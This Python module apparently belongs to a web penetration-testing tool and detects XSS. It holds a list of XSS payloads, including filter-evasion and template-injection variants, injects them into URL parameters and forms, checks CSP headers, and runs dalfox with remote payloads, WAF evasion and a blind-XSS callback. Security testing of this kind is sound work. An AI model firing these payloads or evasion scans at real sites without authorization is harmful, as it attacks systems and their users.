#!/usr/bin/env python3
"""
Wolf Hunter - XSS Tester Module
Reflected, DOM-based, and stored XSS detection with dalfox integration.
"""

import re
import requests
from datetime import datetime
from bs4 import BeautifulSoup
from urllib.parse import urlparse, parse_qs, urlencode, urljoin
from rich.console import Console
from rich.panel import Panel

console = Console()

XSS_PAYLOADS = [
    '<script>alert("WH")</script>',
    '<img src=x onerror=alert("WH")>',
    '<svg onload=alert("WH")>',
    '<body onload=alert("WH")>',
    '"><script>alert("WH")</script>',
    "'-alert('WH')-'",
    '<img src=x onerror=alert`WH`>',
    '<svg/onload=alert("WH")>',
    '"><img src=x onerror=alert("WH")>',
    "javascript:alert('WH')",
    '<details open ontoggle=alert("WH")>',
    '<marquee onstart=alert("WH")>',
    '"><svg/onload=alert("WH")//',
    '<input onfocus=alert("WH") autofocus>',
    '%3Cscript%3Ealert("WH")%3C/script%3E',
    '<scr<script>ipt>alert("WH")</scr</script>ipt>',
    '{{constructor.constructor("alert(1)")()}}',
    "${alert('WH')}",
    '<iframe src="javascript:alert(1)">',
    '<a href="javascript:alert(1)">click</a>',
]


class XSSTester:
    """Cross-Site Scripting (XSS) detection — reflected, stored, DOM-based."""

    def __init__(self, target, config, result_store, tool_executor):
        self.target = target
        self.config = config
        self.results = result_store
        self.executor = tool_executor
        self.findings = []
        self.target_info = config.get("target_info", {})
        self.url = self.target_info.get("url", target)
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": "WolfHunter/1.0"})

    def run(self):
        console.print(Panel("[bold cyan]🎯 Running XSS Testing[/]", border_style="cyan"))
        self._test_reflected_xss()
        self._test_dom_xss()
        self._check_csp_bypass()
        if self.executor.is_available("dalfox"):
            self._run_dalfox()
        self.results.add_findings(self.findings)
        console.print(f"  [green]✓ XSS testing complete: {len(self.findings)} finding(s)[/]")
        return self.findings

    def _add_finding(self, title, severity, description, evidence="", remediation="", owasp="A03:2021 - Injection", tool="XSS Tester", endpoint="", cvss=0.0, cve=""):
        self.findings.append({
            "title": title, "severity": severity, "description": description,
            "evidence": evidence, "remediation": remediation, "owasp_category": owasp,
            "tool_used": tool, "module": "XSSTester", "cvss_score": cvss,
            "cve_id": cve, "endpoint": endpoint or self.url, "timestamp": datetime.now().isoformat(),
        })

    def _test_reflected_xss(self):
        """Test for reflected XSS by injecting payloads into parameters."""
        # Collect testable URLs
        test_urls = []
        all_paths = self.results.get_data("all_paths", [])
        for path in all_paths:
            full_url = path if path.startswith("http") else self.url + path
            if "?" in full_url:
                test_urls.append(full_url)

        # Add common parameter test cases
        for param in ["q", "search", "query", "s", "keyword", "id", "name", "page", "redirect", "url", "msg", "error"]:
            test_urls.append(f"{self.url}?{param}=XSSTEST")

        # Test forms too
        forms = self.results.get_data("forms", [])
        reflected_params = self.results.get_data("reflected_params", [])

        tested_count = 0
        max_tests = {"quick": 5, "standard": 15, "deep": 30}.get(self.config.get("scan_mode", "standard"), 15)

        # First find reflection points with a marker
        marker = "WH7x3k9"
        reflection_points = []

        for url in test_urls[:max_tests]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for pname in params:
                test_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                test_params[pname] = marker
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                try:
                    resp = self.session.get(test_url, timeout=10)
                    if marker in resp.text:
                        reflection_points.append({"url": url, "param": pname, "parsed": parsed})
                except Exception:
                    continue

        # Now test reflected points with XSS payloads
        for rp in reflection_points[:10]:
            parsed = rp["parsed"]
            params = parse_qs(parsed.query)
            for payload in XSS_PAYLOADS[:8]:
                test_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                test_params[rp["param"]] = payload
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                try:
                    resp = self.session.get(test_url, timeout=10)
                    # Check if payload is reflected without encoding
                    if payload in resp.text or payload.replace('"', "&quot;").replace("<", "&lt;") not in resp.text:
                        # Check if the actual script tag/event handler made it through
                        if any(tag in resp.text for tag in ["<script>alert", "onerror=alert", "onload=alert", "ontoggle=alert"]):
                            self._add_finding(
                                f"Reflected XSS on '{rp['param']}'", "high",
                                f"Reflected XSS vulnerability confirmed on parameter '{rp['param']}'.",
                                evidence=f"URL: {test_url}\nPayload: {payload}\nPayload reflected unencoded in response.",
                                remediation="Encode all user-supplied output. Implement Content-Security-Policy.",
                                cvss=6.5, endpoint=test_url,
                            )
                            break
                except Exception:
                    continue

        # Test forms for reflected XSS
        for form in forms[:5]:
            for inp in form["inputs"]:
                if inp["type"] in ("submit", "button", "hidden"):
                    continue
                for payload in XSS_PAYLOADS[:3]:
                    data = {i["name"]: i.get("value", "test") for i in form["inputs"]}
                    data[inp["name"]] = payload
                    try:
                        if form["method"] == "POST":
                            resp = self.session.post(form["action"], data=data, timeout=10)
                        else:
                            resp = self.session.get(form["action"], params=data, timeout=10)
                        if payload in resp.text:
                            self._add_finding(
                                f"Reflected XSS in Form Field '{inp['name']}'", "high",
                                f"XSS payload reflected unencoded in form submission response.",
                                evidence=f"Form: {form['action']}\nField: {inp['name']}\nPayload: {payload}",
                                remediation="Encode all form input values in responses. Use CSP headers.",
                                cvss=6.5, endpoint=form["action"],
                            )
                            break
                    except Exception:
                        continue

    def _test_dom_xss(self):
        """Check for DOM-based XSS patterns in JavaScript."""
        try:
            resp = self.session.get(self.url, timeout=10)
            soup = BeautifulSoup(resp.text, "html.parser")
            js_code = ""
            for script in soup.find_all("script"):
                if script.string:
                    js_code += script.string + "\n"

            dom_sources = ["location.hash", "location.search", "location.href",
                           "document.URL", "document.documentURI", "document.referrer", "window.name"]
            dom_sinks = ["innerHTML", "outerHTML", "document.write", "eval(", ".html(", "$.html("]

            found_sources = [s for s in dom_sources if s in js_code]
            found_sinks = [s for s in dom_sinks if s in js_code]

            if found_sources and found_sinks:
                self._add_finding(
                    "DOM-based XSS Risk (Source-Sink Pattern)", "medium",
                    "JavaScript contains both user-controllable sources and dangerous sinks.",
                    evidence=f"Sources: {found_sources}\nSinks: {found_sinks}",
                    remediation="Sanitize DOM sources before using in sinks. Use textContent instead of innerHTML.",
                    cvss=5.5,
                )
        except Exception:
            pass

    def _check_csp_bypass(self):
        """Check Content-Security-Policy for weaknesses."""
        try:
            resp = self.session.get(self.url, timeout=10)
            csp = resp.headers.get("Content-Security-Policy", "")
            if not csp:
                self._add_finding(
                    "No Content-Security-Policy Header", "medium",
                    "No CSP header found. XSS attacks are not mitigated by CSP.",
                    remediation="Implement a strict CSP policy: default-src 'self'; script-src 'self'",
                    owasp="A05:2021 - Security Misconfiguration", cvss=4.5,
                )
            else:
                weaknesses = []
                if "'unsafe-inline'" in csp:
                    weaknesses.append("unsafe-inline allows inline scripts")
                if "'unsafe-eval'" in csp:
                    weaknesses.append("unsafe-eval allows eval()")
                if "* " in csp or " *;" in csp or csp.strip().endswith("*"):
                    weaknesses.append("Wildcard source allows any domain")
                if "data:" in csp:
                    weaknesses.append("data: URI scheme can bypass CSP")
                if weaknesses:
                    self._add_finding(
                        "Weak Content-Security-Policy", "medium",
                        f"CSP has weaknesses: {'; '.join(weaknesses)}",
                        evidence=f"CSP: {csp}",
                        remediation="Remove unsafe-inline and unsafe-eval. Use nonces or hashes for inline scripts.",
                        owasp="A05:2021 - Security Misconfiguration", cvss=5.0,
                    )
        except Exception:
            pass

    def _detect_oast_ip(self):
        """
        Derive the auto-detected LAN callback IP the same way the OAST subsystem
        does. Reuse core.oast.callback_server.OASTServer._detect_ip if importable;
        otherwise mirror its best-effort UDP-socket detection locally.
        """
        try:
            from core.oast.callback_server import OASTServer
            return OASTServer(host=None, port=int(self.config.get("oast_port", 9999) or 9999))._detect_ip()
        except Exception:
            import socket
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.connect(("8.8.8.8", 80))
                ip = s.getsockname()[0]
                s.close()
                return ip
            except Exception:
                return "127.0.0.1"

    def _dalfox_blind_host(self):
        """
        Resolve the dalfox blind-XSS callback URL (Option B), gated on allow_oast.
        Returns a 'http://<host>:<port>' string, or None if -b must be skipped.
        """
        if self.config.get("allow_oast") is False:
            return None
        try:
            oast_port = int(self.config.get("oast_port", 9999) or 9999)
            oast_host = self.config.get("oast_host")
            if oast_host:
                return f"http://{oast_host}:{oast_port}"
            detected_ip = self._detect_oast_ip()
            return f"http://{detected_ip}:{oast_port}"
        except Exception:
            return None

    def _run_dalfox(self):
        """Run dalfox for automated XSS scanning — deep DOM/mining/remote payloads,
        WAF evasion in deep mode, and blind-XSS callback (Option B) when OAST is on."""
        mode = self.config.get("scan_mode", "standard")
        args = [
            "-u", self.url, "--silence", "--no-color",
            "--deep-domxss", "--mining-dom", "--mining-dict",
            "--remote-payloads", "portswigger,payloadbox",
            "--remote-wordlists", "--follow-redirects", "--worker", "40",
        ]
        if mode == "deep":
            args.append("--waf-evasion")

        # Blind XSS callback (Option B): only when allow_oast is not disabled.
        try:
            blind_host = self._dalfox_blind_host()
            if blind_host:
                args.extend(["-b", blind_host])
        except Exception:
            pass  # never let -b derivation break the dalfox run

        timeout = {"quick": 180, "standard": 600, "deep": 1200}.get(mode, 600)
        rc, stdout, _ = self.executor.run_tool("dalfox", args, timeout=timeout)
        if rc in (0, None) and stdout:
            for line in stdout.splitlines():
                if "[POC]" in line or "[V]" in line:
                    self._add_finding(
                        "XSS Confirmed by DalFox", "high",
                        f"DalFox confirmed XSS vulnerability.",
                        evidence=line[:300], tool="dalfox", cvss=6.5,
                    )
